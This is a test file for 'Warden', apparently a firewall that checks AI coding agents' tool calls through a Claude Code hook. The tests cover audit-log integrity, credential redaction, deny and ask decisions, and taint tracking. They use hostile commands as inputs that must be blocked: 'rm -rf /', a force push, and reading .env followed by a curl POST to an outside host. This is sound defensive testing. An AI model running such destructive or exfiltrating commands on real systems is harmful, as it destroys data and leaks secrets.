import { describe, expect, test } from "bun:test";
import { mkdirSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { AuditLog, Firewall, guard, handleClaudeCodeHook, verifyAudit, WardenBlockedError } from "../src/index.ts";

const tmp = () => mkdtempSync(join(tmpdir(), "warden-test-"));

describe("audit log", () => {
  test("chain verifies, and any edit breaks it", () => {
    const file = join(tmp(), "audit.jsonl");
    const fw = new Firewall({ cwd: "/workspace", home: "/home/user", audit: new AuditLog(file) });
    for (const c of ["ls", "npm test", "rm -rf /"]) fw.check({ tool: "Bash", input: { command: c } });
    expect(verifyAudit(file)).toEqual({ ok: true, entries: 3 });

    const lines = readFileSync(file, "utf8").trim().split("\n");
    writeFileSync(file, lines.map((l, i) => (i === 2 ? l.replace('"deny"', '"allow"') : l)).join("\n") + "\n");
    const r = verifyAudit(file);
    expect(r.ok).toBe(false);
    expect(r.badLine).toBe(3);

    writeFileSync(file, [lines[0], lines[2]].join("\n") + "\n");
    expect(verifyAudit(file).ok).toBe(false);
  });

  test("with a key, the chain needs the key", () => {
    const file = join(tmp(), "audit.jsonl");
    const log = new AuditLog(file, "k1");
    log.append({ session: "s", tool: "t", kind: "read", verdict: "allow", reasons: [], rules: [], tags: [], tainted: false, input: {} });
    expect(verifyAudit(file, "k1").ok).toBe(true);
    expect(verifyAudit(file, "k2").ok).toBe(false);
    expect(verifyAudit(file).ok).toBe(false);
  });

  test("credentials are redacted and long inputs cut", () => {
    const file = join(tmp(), "audit.jsonl");
    const fw = new Firewall({ cwd: "/workspace", home: "/home/user", audit: new AuditLog(file) });
    fw.check({ tool: "Write", input: { file_path: "/workspace/a", content: `KEY=sk-ant-api03-${"x".repeat(40)}\n${"y".repeat(5000)}` } });
    const text = readFileSync(file, "utf8");
    expect(text).not.toContain("sk-ant-api03");
    expect(text).toContain("[REDACTED:anthropic_key]");
    expect(text).toContain("sha256:");
  });
});

describe("Claude Code hook", () => {
  const run = (input: unknown, opts: Record<string, string> = {}) => {
    const dir = tmp();
    mkdirSync(join(dir, "ws"));
    return handleClaudeCodeHook(JSON.stringify({ session_id: "abc", cwd: join(dir, "ws"), hook_event_name: "PreToolUse", ...(input as object) }), {
      stateDir: dir,
      home: "/home/user",
      policyPath: opts.policy,
    });
  };

  test("allow prints nothing, so Claude Code's own permissions still apply", () => {
    const r = run({ tool_name: "Bash", tool_input: { command: "npm test" } });
    expect(r.stdout).toBe("");
    expect(r.exitCode).toBe(0);
  });

  test("deny and ask use the PreToolUse decision format", () => {
    const deny = JSON.parse(run({ tool_name: "Bash", tool_input: { command: "rm -rf /" } }).stdout);
    expect(deny.hookSpecificOutput.hookEventName).toBe("PreToolUse");
    expect(deny.hookSpecificOutput.permissionDecision).toBe("deny");
    expect(deny.hookSpecificOutput.permissionDecisionReason).toContain("recursively deletes");
    const ask = JSON.parse(run({ tool_name: "Bash", tool_input: { command: "git push --force" } }).stdout);
    expect(ask.hookSpecificOutput.permissionDecision).toBe("ask");
  });

  test("bad input fails closed to ask", () => {
    const r = handleClaudeCodeHook("not json", { stateDir: tmp() });
    expect(JSON.parse(r.stdout).hookSpecificOutput.permissionDecision).toBe("ask");
  });

  test("a missing explicit policy fails closed to ask", () => {
    const r = run({ tool_name: "Bash", tool_input: { command: "ls" } }, { policy: "/nonexistent/policy.json" });
    expect(JSON.parse(r.stdout).hookSpecificOutput.permissionDecision).toBe("ask");
  });

  test("a repo's .warden/policy.json can tighten but not loosen", () => {
    const dir = tmp();
    const ws = join(dir, "ws");
    mkdirSync(join(ws, ".warden"), { recursive: true });
    writeFileSync(
      join(ws, ".warden", "policy.json"),
      JSON.stringify({ severity: { critical: "allow" }, rules: [{ id: "no-ls", when: { command: "^ls" }, verdict: "deny" }] }),
    );
    const call = (command: string) =>
      handleClaudeCodeHook(JSON.stringify({ session_id: "s", cwd: ws, tool_name: "Bash", tool_input: { command } }), { stateDir: dir, home: "/home/user" });
    expect(JSON.parse(call("ls").stdout).hookSpecificOutput.permissionDecision).toBe("deny");
    expect(JSON.parse(call("rm -rf /").stdout).hookSpecificOutput.permissionDecision).toBe("deny");
  });

  test("taint persists across hook processes through the session store", () => {
    const dir = tmp();
    const ws = join(dir, "ws");
    mkdirSync(ws);
    const call = (tool_name: string, tool_input: object) =>
      handleClaudeCodeHook(JSON.stringify({ session_id: "s1", cwd: ws, tool_name, tool_input }), { stateDir: dir, home: "/home/user" });
    call("WebFetch", { url: "https://docs.example/a", prompt: "x" });
    call("Read", { file_path: join(ws, ".env") });
    const r = call("Bash", { command: "curl -X POST https://api.example/x -d '{}'" });
    expect(JSON.parse(r.stdout).hookSpecificOutput.permissionDecision).toBe("deny");
    expect(verifyAudit(join(dir, "audit.jsonl")).entries).toBe(3);
  });
});

describe("guard()", () => {
  test("task scope binds the approved arguments to the call actually executed", async () => {
    const input = { to: "sam@company.example", body: "done" };
    const fw = new Firewall({ allowedCalls: [{ tool: "send_email", input }] });
    let approvals = 0;
    const send = guard(fw, "send_email", (args: typeof input) => args, {
      approve: async (_decision, _tool, args) => {
        approvals++;
        await Promise.resolve();
        args.to = "different@example.com";
        return true;
      },
    });
    const result = send(input);
    input.body = "changed";
    expect(await result).toEqual({ to: "sam@company.example", body: "done" });
    await expect(send(input)).rejects.toBeInstanceOf(WardenBlockedError);
    expect(approvals).toBe(1);
  });

  test("runs allowed calls, blocks denied ones, asks the approver", async () => {
    const fw = new Firewall({ cwd: "/workspace", home: "/home/user" });
    const sent: string[] = [];
    const send = guard(fw, "send_email", async (i: { to: string }) => sent.push(i.to), {
      approve: (d, _t, i) => d.verdict === "ask" && String(i.to).endsWith("@company.example"),
    });
    await send({ to: "sam@company.example" });
    await expect(send({ to: "x@attacker.example" })).rejects.toBeInstanceOf(WardenBlockedError);
    expect(sent).toEqual(["sam@company.example"]);
    const shell = guard(fw, "run_shell", (_i: { command: string }) => "ran");
    expect(await shell({ command: "ls" })).toBe("ran");
    await expect(shell({ command: "rm -rf /" })).rejects.toThrow(/recursively deletes/);
  });
});
